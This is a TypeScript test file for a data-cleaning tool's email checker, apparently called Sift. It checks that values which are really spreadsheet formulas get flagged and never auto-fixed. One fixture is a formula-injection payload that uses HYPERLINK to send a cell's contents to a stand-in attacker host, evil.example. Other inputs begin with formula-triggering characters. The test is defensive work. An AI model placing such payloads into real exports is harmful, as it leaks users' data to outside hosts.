// Spreadsheet formulas: the email fix must not sign off on one, and the side
// files Sift writes (changes.csv, flagged.csv) show such cells as text. The
// data file itself keeps its bytes, so undo stays exact.
import { afterAll, describe, expect, it } from "vitest";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { email } from "./formats";
const dir = mkdtempSync(join(tmpdir(), "sift-formula-"));
afterAll(() => rmSync(dir, { recursive: true, force: true }));

const HYPERLINK = '=HYPERLINK("http://evil.example/?x="&A1;"click")@x.com';

describe("the email checker and formulas", () => {
  it("flags an address that is really a formula, never fixes it", () => {
    for (const v of [HYPERLINK, "+carol@example.com", "-x@example.com", "@x@example.com", 'a"b@example.com']) {
      const r = email.check(v);
      expect(r.status, v).toBe("flag");
    }
    expect(email.check(HYPERLINK)).toMatchObject({ reason: "it looks like a spreadsheet formula" });
    expect(email.check("carol+news@example.com").status).toBe("standard");
  });
});
